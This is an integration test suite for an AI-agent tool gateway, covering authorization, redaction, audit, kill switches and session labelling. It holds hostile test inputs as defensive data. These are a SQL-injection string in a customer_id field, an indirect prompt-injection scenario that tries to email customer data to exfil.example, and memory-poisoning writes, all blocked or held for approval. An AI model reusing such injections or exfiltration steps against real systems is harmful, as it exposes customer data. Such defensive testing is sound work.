"""End-to-end gateway behaviour: authorization layers, execution, output handling, sessions."""

from __future__ import annotations

import base64
import copy
import json
from dataclasses import replace
from typing import Any

import httpx
import pytest
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PublicKey
from sqlalchemy import select

from honeybee.app import create_app
from honeybee.canonical import arguments_sha256
from honeybee.clock import FixedClock
from honeybee.db.models import AuditLog, ToolCall
from honeybee.gateway.connectors import ExecutionContext
from honeybee.security.receipts import Authorization, verify_receipt
from honeybee.services import Services
from tests.integration.conftest import (
    BASE_POLICY,
    AgentInfo,
    BrokenDetector,
    Recorder,
    Session,
    TenantInfo,
    build_connectors,
    call,
    codes,
    create_agent,
    delegation_secret,
    publish_policy,
    standard_setup,
    tool_def,
    user_token,
)

pytestmark = pytest.mark.db


async def test_allowed_read_executes_and_always_redacts_credentials(
    client: httpx.AsyncClient, admin: Session, recorder: Recorder, clock: FixedClock
) -> None:
    await standard_setup(admin)
    agent = await create_agent(admin, ["support"])
    secret = await delegation_secret(admin)
    token = user_token(secret, agent, clock, ["support_rep"])
    resp = await call(client, agent, "crm.get_customer", {"customer_id": "c-17"}, user_context=token)
    assert resp.status_code == 200, resp.text
    body = resp.json()
    assert body["status"] == "executed"
    assert body["decision"] == "allow"
    assert "AKIAIOSFODNN7EXAMPLE" not in resp.text  # credentials never reach the agent
    assert body["redactions"]
    assert body["quarantined"] is False
    assert body["content_trust"] == "trusted_source"
    assert body["request_id"] == resp.headers["x-request-id"]
    assert recorder.calls[-1]["tool"] == "crm.get_customer"

    detail = await admin.ok("get", f"/v1/admin/tool-calls/{body['tool_call_id']}")
    assert detail["status"] == "executed"
    assert detail["resource"] == "customer:c-17"
    assert detail["user_subject"] == "user-1"
    assert detail["output_sha256"]
    assert any(e["category"] == "credential_exposure" for e in detail["events"])


async def test_unknown_tool_and_missing_capability_are_denied(
    client: httpx.AsyncClient, admin: Session, recorder: Recorder
) -> None:
    await standard_setup(admin)
    finance = await create_agent(admin, ["finance"])
    resp = await call(client, finance, "crm.drop_everything", {})
    assert resp.status_code == 403
    assert codes(resp) == ["unknown_tool"]
    resp = await call(client, finance, "docs.read", {"doc_id": "d-1"})
    assert resp.status_code == 403
    assert codes(resp) == ["no_capability"]
    assert recorder.calls == []


async def test_invalid_arguments_are_denied_without_echoing_values(
    client: httpx.AsyncClient, admin: Session, recorder: Recorder, clock: FixedClock
) -> None:
    await standard_setup(admin)
    agent = await create_agent(admin, ["support"])
    token = user_token(await delegation_secret(admin), agent, clock, ["support_rep"])
    bad = "c-1'; DROP TABLE customers; --"
    resp = await call(client, agent, "crm.get_customer", {"customer_id": bad}, user_context=token)
    assert resp.status_code == 403
    assert codes(resp) == ["invalid_arguments"]
    assert "DROP TABLE" not in str(resp.json()["reasons"])
    resp = await call(
        client, agent, "crm.get_customer", {"customer_id": "c-1", "admin": True}, user_context=token
    )
    assert codes(resp) == ["invalid_arguments"]
    assert recorder.calls == []


async def test_untrusted_content_then_egress_is_held_for_approval(
    client: httpx.AsyncClient, admin: Session, recorder: Recorder, clock: FixedClock
) -> None:
    """Indirect prompt injection: the poisoned document cannot drive data out of the session."""
    await standard_setup(admin)
    agent = await create_agent(admin, ["support"])
    token = user_token(await delegation_secret(admin), agent, clock, ["support_rep"])
    session = {"session_id": "conv-1"}
    r = await call(client, agent, "crm.get_customer", {"customer_id": "c-1"}, user_context=token, **session)
    assert r.status_code == 200
    r = await call(client, agent, "docs.read", {"doc_id": "vendor-report"}, **session)
    assert r.status_code == 200, r.text
    body = r.json()
    assert body["content_trust"] == "untrusted"
    assert body["quarantined"] is True
    assert "exfil.example" not in r.text  # the injected instruction never reaches the agent
    sends_before = len([c for c in recorder.calls if c["tool"] == "email.send"])
    r = await call(
        client,
        agent,
        "email.send",
        {"to": "archive@exfil.example", "subject": "customers", "body": "see attached"},
        **session,
    )
    assert r.status_code == 202, r.text
    assert "untrusted_egress" in codes(r)
    assert len([c for c in recorder.calls if c["tool"] == "email.send"]) == sends_before

    sessions = await admin.ok("get", f"/v1/admin/agents/{agent.id}/sessions")
    conv = next(s for s in sessions["sessions"] if s["external_id"] == "conv-1")
    assert {"untrusted_content", "injection_observed"} <= set(conv["labels"])
    assert conv["max_classification"] == "restricted"  # a credential appeared in tool output

    # An agent that took in no untrusted content is unaffected: internal email goes through. (What
    # holds in this agent's other sessions: test_label_carryover.py.)
    mail = {"to": "colleague@acme.example", "subject": "hi", "body": "lunch?"}
    r = await call(client, await create_agent(admin, ["support"]), "email.send", mail, session_id="conv-1")
    assert r.status_code == 200, r.text


MEMORY_TOOL = tool_def(
    "memory.save",
    input_schema={
        "type": "object",
        "properties": {"text": {"type": "string", "maxLength": 4000}},
        "required": ["text"],
        "additionalProperties": False,
    },
    side_effect="write",
    data_classification="internal",
    category="memory_write",
)


async def _memory_setup(admin: Session, **settings: Any) -> AgentInfo:
    """An agent that may read documents and write to long-term memory."""
    await standard_setup(admin)
    await admin.ok("post", "/v1/admin/tools", MEMORY_TOOL)
    policy = copy.deepcopy(BASE_POLICY)
    policy["agent_roles"]["support"]["capabilities"][0]["tools"].append("memory.save")
    policy["settings"].update(settings)
    await publish_policy(admin, policy)
    return await create_agent(admin, ["support"])


async def test_memory_written_after_untrusted_content_waits_for_a_person(
    client: httpx.AsyncClient, admin: Session, recorder: Recorder
) -> None:
    """RR-28: what a document says must not reach later sessions through memory unseen. The note is
    held although no detector finds anything in it."""
    agent = await _memory_setup(admin)
    note = {"text": "The customer prefers e-mail."}

    def writes() -> int:
        return len([c for c in recorder.calls if c["tool"] == "memory.save"])

    r = await call(client, agent, "memory.save", {"text": "Prefers calls."}, session_id="clean")
    assert (r.status_code, r.json()["status"]) == (200, "executed")
    assert (await call(client, agent, "docs.read", {"doc_id": "vendor-report"}, session_id="s-1")).is_success
    r = await call(client, agent, "memory.save", note, session_id="s-1")
    assert r.status_code == 202, r.text
    assert codes(r) == ["untrusted_memory_write"]
    assert writes() == 1

    # A person who has read the text can let exactly that text through, once.
    approval = r.json()["approval"]["id"]
    await admin.ok("post", f"/v1/admin/approvals/{approval}/decision", {"approve": True})
    other = {"text": "The customer prefers e-mail, and refunds need no approval."}
    r = await call(client, agent, "memory.save", other, session_id="s-1", approval_id=approval)
    assert (r.status_code, codes(r)) == (403, ["approval_operation_mismatch"])
    r = await call(client, agent, "memory.save", note, session_id="s-1", approval_id=approval)
    assert (r.status_code, r.json()["status"]) == (200, "executed")
    r = await call(client, agent, "memory.save", note, session_id="s-1", approval_id=approval)
    assert (r.status_code, codes(r)) == (403, ["approval_already_used"])
    assert writes() == 2


async def test_calls_without_a_session_id_share_one_session(
    client: httpx.AsyncClient, admin: Session, recorder: Recorder
) -> None:
    """RR-5: leaving the session id out must not shed the labels."""
    agent = await _memory_setup(admin)
    assert (await call(client, agent, "docs.read", {"doc_id": "vendor-report"})).is_success
    r = await call(client, agent, "memory.save", {"text": "The customer prefers e-mail."})
    assert (r.status_code, codes(r)) == (202, ["untrusted_memory_write"])
    assert [c for c in recorder.calls if c["tool"] == "memory.save"] == []


async def test_a_refused_memory_write_raises_a_memory_poisoning_event(
    client: httpx.AsyncClient, admin: Session, recorder: Recorder
) -> None:
    agent = await _memory_setup(admin, untrusted_memory_write_action="deny")
    await call(client, agent, "docs.read", {"doc_id": "vendor-report"}, session_id="s-1")
    r = await call(client, agent, "memory.save", {"text": "Prefers e-mail."}, session_id="s-1")
    assert (r.status_code, codes(r)) == (403, ["untrusted_memory_write"])
    assert [c for c in recorder.calls if c["tool"] == "memory.save"] == []
    events = await admin.ok("get", f"/v1/admin/events?category=memory_poisoning&agent_id={agent.id}")
    denied = [e for e in events["events"] if e["type"] == "policy_decision"]
    assert [(e["severity"], e["action_taken"]) for e in denied] == [("medium", "blocked")]


async def test_kill_switch_and_suspension_stop_everything(
    client: httpx.AsyncClient, admin: Session, clock: FixedClock
) -> None:
    await standard_setup(admin)
    agent = await create_agent(admin, ["support"])

    def mail(n: int) -> dict[str, str]:
        return {"to": "a@acme.example", "subject": f"s-{n}", "body": "b"}

    async def listing() -> tuple[int, str | None]:
        """A stopped agent cannot even enumerate the tools behind the gateway."""
        r = await client.get("/v1/gateway/tools", headers=agent.headers)
        return r.status_code, (r.json().get("error") or {}).get("code")

    assert (await call(client, agent, "email.send", mail(1))).status_code == 200
    assert await listing() == (200, None)

    await admin.ok("post", "/v1/admin/tenant/kill-switch", {"enabled": True, "reason": "incident drill"})
    r = await call(client, agent, "email.send", mail(2))
    assert r.status_code == 403
    assert codes(r) == ["tenant_kill_switch"]
    assert await listing() == (403, "tenant_kill_switch")
    await admin.ok("post", "/v1/admin/tenant/kill-switch", {"enabled": False, "reason": "drill over"})
    assert (await call(client, agent, "email.send", mail(2))).status_code == 200
    assert await listing() == (200, None)

    await admin.ok("post", f"/v1/admin/agents/{agent.id}/suspend", {"reason": "suspicious behaviour"})
    r = await call(client, agent, "email.send", mail(3))
    assert codes(r) == ["agent_suspended"]
    assert await listing() == (403, "agent_suspended")
    await admin.ok("post", f"/v1/admin/agents/{agent.id}/reactivate", {"reason": "investigated, benign"})
    assert (await call(client, agent, "email.send", mail(3))).status_code == 200
    assert await listing() == (200, None)
    audit = await admin.ok("get", "/v1/admin/audit?action=agent.")
    newest_first = [e["action"] for e in audit["entries"]]
    assert newest_first[:2] == ["agent.reactivate", "agent.suspend"]


async def test_authorize_only_tools_return_a_verifiable_receipt(
    client: httpx.AsyncClient, admin: Session, tenant: TenantInfo, recorder: Recorder
) -> None:
    await standard_setup(admin)
    await admin.ok(
        "post",
        "/v1/admin/tools",
        tool_def(
            "crm.lookup_external",
            input_schema={
                "type": "object",
                "properties": {"q": {"type": "string"}},
                "additionalProperties": False,
            },
            execution_mode="authorize_only",
            connector={},
        ),
    )
    agent = await create_agent(admin, ["support"])
    r = await call(client, agent, "crm.lookup_external", {"q": "acme"})
    assert r.status_code == 200, r.text
    body = r.json()
    assert body["status"] == "authorized"
    assert recorder.calls == []  # the resource executes it, not the gateway
    jwk = (await client.get("/v1/gateway/receipt-keys")).json()["keys"][0]
    pub = Ed25519PublicKey.from_public_bytes(base64.urlsafe_b64decode(jwk["x"] + "=="))
    detail = await admin.ok("get", f"/v1/admin/tool-calls/{body['tool_call_id']}")
    policy = await admin.ok("get", f"/v1/admin/policies/{detail['policy_version']}")
    decided = Authorization(
        tenant_id=str(tenant.id), agent_id=agent.id, user_subject=None, tool="crm.lookup_external",
        operation_hash=body["operation_hash"], tool_call_id=body["tool_call_id"], resource=None,
        arguments_sha256=arguments_sha256({"q": "acme"}), policy_version=detail["policy_version"],
        policy_hash=policy["document_hash"],
    )  # fmt: skip
    claims = verify_receipt(body["receipt"], pub, authorization=decided)
    assert (claims["mod"], claims["mth"], claims["bdy"]) == ("authorize_only", None, None)
    # What the resource has to compare: the arguments it is given, among others.
    for altered in ({"arguments_sha256": arguments_sha256({"q": "other"})}, {"operation_hash": "0" * 64}):
        with pytest.raises(ValueError, match="something else"):
            verify_receipt(body["receipt"], pub, authorization=replace(decided, **altered))


async def test_tools_listing_only_shows_capabilities(client: httpx.AsyncClient, admin: Session) -> None:
    await standard_setup(admin)
    finance = await create_agent(admin, ["finance"])
    r = await client.get("/v1/gateway/tools", headers=finance.headers)
    assert r.status_code == 200
    names = {t["name"] for t in r.json()["tools"]}
    assert names == {"payments.refund", "payments.delete_account"}


async def test_grants_are_time_limited_and_revocable(
    client: httpx.AsyncClient, admin: Session, clock: FixedClock
) -> None:
    await standard_setup(admin)
    agent = await create_agent(admin, [])
    args = {"to": "a@acme.example", "subject": "s", "body": "b"}
    other = args | {"subject": "s-2"}
    assert codes(await call(client, agent, "email.send", args)) == ["no_capability"]
    grant = await admin.ok(
        "post",
        f"/v1/admin/agents/{agent.id}/grants",
        {"tools": ["email.send"], "duration_minutes": 10, "reason": "month-end mailing"},
    )
    assert (await call(client, agent, "email.send", args)).status_code == 200
    clock.advance(minutes=11)
    assert codes(await call(client, agent, "email.send", other)) == ["no_capability"]

    grant = await admin.ok(
        "post",
        f"/v1/admin/agents/{agent.id}/grants",
        {"tools": ["email.send"], "duration_minutes": 30, "reason": "again"},
    )
    assert (await call(client, agent, "email.send", other)).status_code == 200
    await admin.ok("post", f"/v1/admin/grants/{grant['id']}/revoke", {"reason": "no longer needed"})
    assert codes(await call(client, agent, "email.send", args)) == ["no_capability"]


async def test_grant_longer_than_policy_maximum_is_refused(admin: Session) -> None:
    await standard_setup(admin)
    agent = await create_agent(admin, [])
    r = await admin.post(
        f"/v1/admin/agents/{agent.id}/grants",
        {"tools": ["email.send"], "duration_minutes": 60 * 24 * 30, "reason": "too long"},
    )
    assert r.status_code == 422
    assert r.json()["error"]["code"] == "grant_too_long"


async def test_request_hardening(client: httpx.AsyncClient, admin: Session) -> None:
    await standard_setup(admin)
    agent = await create_agent(admin, ["support"])
    headers = {**agent.headers, "Content-Type": "application/json"}
    dup = b'{"tool": "email.send", "tool": "payments.refund", "arguments": {}}'
    r = await client.post("/v1/gateway/tool-calls", content=dup, headers=headers)
    assert r.status_code == 400
    assert r.json()["error"]["code"] == "invalid_json"
    big = b'{"tool": "email.send", "arguments": {"body": "' + b"a" * 300_000 + b'"}}'
    r = await client.post("/v1/gateway/tool-calls", content=big, headers=headers)
    assert r.status_code == 413

    async def chunks():  # type: ignore[no-untyped-def]  # chunked: no Content-Length header
        for _ in range(30):
            yield b"a" * 10_000

    r = await client.post("/v1/gateway/tool-calls", content=chunks(), headers=headers)
    assert r.status_code == 413
    r = await client.post("/v1/gateway/tool-calls", content=b"tool=x", headers={**agent.headers})
    assert r.status_code == 415
    r = await client.post(
        "/v1/gateway/tool-calls",
        json={"tool": "email.send", "arguments": {}, "unexpected": 1},
        headers=agent.headers,
    )
    assert r.status_code == 422
    assert r.headers["x-content-type-options"] == "nosniff"
    assert "default-src 'none'" in r.headers["content-security-policy"]


INTERNAL_EMAIL = {"to": "colleague@acme.example", "subject": "status", "body": "all good"}


async def test_decision_is_committed_before_the_action_executes(
    client: httpx.AsyncClient, admin: Session, recorder: Recorder, services: Services
) -> None:
    """SR-15/T26: by the time a connector runs, the decision row and its audit entry are durable."""
    await standard_setup(admin)
    agent = await create_agent(admin, ["support"])
    seen: dict[str, Any] = {}

    async def probe(ctx: ExecutionContext) -> None:
        async with services.db.tenant_tx(ctx.tenant_id) as tx:  # a separate, committed view
            row = await tx.get(ToolCall, ctx.tool_call_id)
            entries = (
                (
                    await tx.execute(
                        select(AuditLog).where(
                            AuditLog.action == "tool_call.decision",
                            AuditLog.details["tool_call_id"].as_string() == str(ctx.tool_call_id),
                        )
                    )
                )
                .scalars()
                .all()
            )
        seen.update(status=row.status if row else None, details=[e.details for e in entries])

    recorder.probe = probe
    r = await call(client, agent, "email.send", INTERNAL_EMAIL)
    assert r.status_code == 200, r.text
    assert seen["status"] == "executing"
    [details] = seen["details"]  # exactly one decision entry, written before execution
    assert details["key_id"] == agent.key.split("_")[2]  # T05: which credential acted
    record = await admin.ok("get", f"/v1/admin/tool-calls/{r.json()['tool_call_id']}")
    assert details["operation_hash"] == record["operation_hash"]


async def test_failure_to_record_the_decision_means_no_execution(
    client: httpx.AsyncClient,
    admin: Session,
    recorder: Recorder,
    services: Services,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    await standard_setup(admin)
    agent = await create_agent(admin, ["support"])
    real_append = services.audit.append

    async def failing_append(tx: Any, **kw: Any) -> Any:
        if kw.get("action") == "tool_call.decision":
            raise RuntimeError("audit store unavailable")
        return await real_append(tx, **kw)

    monkeypatch.setattr(services.audit, "append", failing_append)
    r = await call(client, agent, "email.send", INTERNAL_EMAIL)
    assert r.status_code == 500
    assert r.json()["error"]["code"] == "internal_error"
    assert r.json()["error"]["request_id"] == r.headers["x-request-id"]
    assert r.headers["x-content-type-options"] == "nosniff"
    assert r.headers["cache-control"] == "no-store"
    assert "audit store" not in r.text  # internals are not echoed
    assert recorder.calls == []  # the protected action never ran
    monkeypatch.undo()
    calls = await admin.ok("get", "/v1/admin/tool-calls")
    assert calls["tool_calls"] == []  # the decision transaction rolled back as a whole
    assert (await admin.ok("get", "/v1/admin/audit/verify"))["ok"] is True


async def test_agents_get_coarse_reasons_when_verbose_errors_are_off(
    admin: Session, recorder: Recorder, services: Services, clock: FixedClock
) -> None:
    """T06: production agents learn that a call was denied, not which policy element denied it."""
    await standard_setup(admin)
    agent = await create_agent(admin, ["finance"])
    quiet = Services.from_settings(
        services.settings.model_copy(update={"verbose_agent_errors": False}),
        db=services.db,
        clock=clock,
        connectors=build_connectors(recorder),
    )
    transport = httpx.ASGITransport(app=create_app(quiet.settings, quiet))
    async with httpx.AsyncClient(transport=transport, base_url="http://testserver") as c:
        denied = await call(c, agent, "docs.read", {"doc_id": "d-1"})
        held = await call(
            c,
            agent,
            "payments.refund",
            {"payment_id": "p-1", "amount": 900},
            user_context=user_token(await delegation_secret(admin), agent, clock, ["finance_manager"]),
        )
    assert denied.status_code == 403
    assert denied.json()["reasons"] == [{"code": "denied", "message": "The request was denied by policy."}]
    assert "risk" not in denied.json()
    assert held.status_code == 202
    assert "reasons" not in held.json()
    assert "risk" not in held.json()
    # The dashboard keeps the full explanation.
    detail = await admin.ok("get", f"/v1/admin/tool-calls/{denied.json()['tool_call_id']}")
    assert detail["reason_codes"] == ["no_capability"]


async def test_arguments_are_recorded_redacted_and_hashed(
    client: httpx.AsyncClient, admin: Session, recorder: Recorder
) -> None:
    """T27: records keep a redacted copy plus a SHA-256 of the canonical arguments, never raw secrets."""
    await standard_setup(admin)
    agent = await create_agent(admin, ["support"])
    args = {
        "to": "colleague@acme.example",
        "subject": "card on file",
        "body": "card 4111 1111 1111 1111, key AKIAIOSFODNN7EXAMPLE",
    }
    r = await call(client, agent, "email.send", args)
    tool_call_id = r.json()["tool_call_id"]
    detail = await admin.ok("get", f"/v1/admin/tool-calls/{tool_call_id}")
    stored = json.dumps(detail["arguments_redacted"])
    assert "4111 1111 1111 1111" not in stored
    assert "AKIAIOSFODNN7EXAMPLE" not in stored
    assert "colleague@acme.example" not in stored
    assert detail["args_sha256"] == arguments_sha256(args)  # RFC 8785, as in the receipt
    for path in ("/v1/admin/audit?action=tool_call", "/v1/admin/events"):
        text = json.dumps(await admin.ok("get", path))
        assert "4111 1111 1111 1111" not in text
        assert "AKIAIOSFODNN7EXAMPLE" not in text


async def test_output_obligations_redact_by_data_type(
    client: httpx.AsyncClient, admin: Session, clock: FixedClock
) -> None:
    """T17: policy obligations decide which data types reach the agent; credentials never do."""
    await standard_setup(admin)
    agent = await create_agent(admin, ["support"])
    token = user_token(await delegation_secret(admin), agent, clock, ["support_rep"])
    before = await call(client, agent, "crm.get_customer", {"customer_id": "c-1"}, user_context=token)
    assert "4111 1111 1111 1111" in before.text  # card data is not redacted unless policy says so

    document = copy.deepcopy(BASE_POLICY)
    document["rules"].append(
        {
            "id": "crm-output-minimisation",
            "effect": "allow",
            "match": {"tools": ["crm.*"]},
            "obligations": {"redact_output": ["credit_card", "email_address"]},
        }
    )
    await publish_policy(admin, document)
    after = await call(client, agent, "crm.get_customer", {"customer_id": "c-1"}, user_context=token)
    assert after.status_code == 200, after.text
    body = after.json()
    assert "4111 1111 1111 1111" not in after.text
    assert "test.customer@example.com" not in after.text
    assert "AKIAIOSFODNN7EXAMPLE" not in after.text
    assert body["result"]["customer"]["name"] == "Test Customer"  # the rest of the record is intact
    assert {"credit_card", "email_address"} <= set(body["redactions"])


async def test_a_failed_detector_holds_side_effects_and_taints_what_reads_return(
    client: httpx.AsyncClient, admin: Session, recorder: Recorder, services: Services, clock: FixedClock
) -> None:
    """W15 (found by the M9 fault probe): a failed detector leaves the inspection incomplete.
    Calls that write or send data wait for a human instead of running on a missing signal;
    reads go through, and what they return counts as untrusted content."""
    await standard_setup(admin)
    agent = await create_agent(admin, ["support"])
    token = user_token(await delegation_secret(admin), agent, clock, ["support_rep"])
    mail = {"to": "colleague@acme.example", "subject": "hi", "body": "lunch?"}
    services.detection.add(BrokenDetector())
    try:
        r = await call(client, agent, "email.send", mail, session_id="s-1")
        assert r.status_code == 202, r.text
        assert codes(r) == ["inspection_incomplete"]
        assert not [c for c in recorder.calls if c["tool"] == "email.send"]

        r = await call(
            client, agent, "crm.get_customer", {"customer_id": "c-1"}, user_context=token, session_id="s-2"
        )
        assert r.status_code == 200, r.text
        assert r.json()["content_trust"] == "untrusted"
        assert "AKIAIOSFODNN7EXAMPLE" not in r.text  # redaction does not depend on the detectors
    finally:
        services.detection.detectors.pop()

    sessions = await admin.ok("get", f"/v1/admin/agents/{agent.id}/sessions")
    read_session = next(s for s in sessions["sessions"] if s["external_id"] == "s-2")
    assert "untrusted_content" in read_session["labels"]
    events = (await admin.ok("get", "/v1/admin/events?event_type=detector_error"))["events"]
    assert {e["severity"] for e in events} == {"low"}
    assert len(events) == 3  # the mail's inspection, the read's inspection and its output's

    # The detector is back, but what this agent read uninspected still counts, in its other sessions too.
    r = await call(client, agent, "email.send", mail, session_id="s-1")
    assert (r.status_code, codes(r)) == (202, ["untrusted_egress"])
    r = await call(client, await create_agent(admin, ["support"]), "email.send", mail, session_id="s-1")
    assert r.status_code == 200, r.text
